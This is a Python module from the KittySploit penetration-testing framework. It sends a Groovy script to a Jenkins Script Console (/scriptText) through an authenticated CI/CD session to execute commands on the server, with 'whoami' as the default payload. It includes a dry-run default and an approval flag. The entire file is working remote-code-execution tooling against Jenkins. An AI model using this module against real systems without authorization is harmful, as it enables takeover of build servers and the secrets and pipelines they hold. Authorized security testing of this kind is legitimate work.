#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Jenkins Script Console execution (requires Overall/RunScripts or admin)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.cicd.cicd_session_mixin import CicdSessionMixin
from lib.protocols.cicd.client import JenkinsApiClient


class Module(Post, CicdSessionMixin):
    __info__ = {
        "name": "Jenkins Script Console",
        "description": "POST Groovy to /scriptText when the API token has script rights.",
        "author": "KittySploit Team",
        "session_type": SessionType.CICD,
        "tags": ["jenkins", "rce", "cicd"],
        "agent": {
            "risk": "intrusive",
            "effects": ["active_exploitation"],
            "approval_required": True,
            "chain": {"suggested_followups": []},
        },
    }

    script = OptString(
        'println "whoami: " + new ProcessBuilder("whoami").start().text',
        "Groovy script body",
        False,
    )
    dry_run = OptBool(True, "Print script only without sending", False)

    def check(self):
        client = self.open_cicd()
        return self.cicd_platform == "jenkins" and bool(client.ping().get("ok"))

    def run(self):
        if self.cicd_platform != "jenkins":
            print_error("Jenkins session required")
            return False
        groovy = str(self.script or "").strip()
        if not groovy:
            print_error("Empty script")
            return False
        if bool(self.dry_run):
            print_warning("dry_run=true — script not submitted")
            print_info(groovy[:2000])
            return self.module_result(success=True, data={"dry_run": True, "script": groovy})

        client = self.open_cicd()
        api = client if isinstance(client, JenkinsApiClient) else JenkinsApiClient(
            client.base_url,
            token=client.token,
            username=client.username,
            password=client.password,
            verify_ssl=client.session.verify,
        )
        result = api.run_script_console(groovy)
        if result.get("ok"):
            print_success("Script console responded")
            print_info((result.get("output") or "")[:4000])
        else:
            print_error(f"Script console HTTP {result.get('status')}")
            print_info((result.get("output") or "")[:800])

        return self.module_result(success=bool(result.get("ok")), data=result)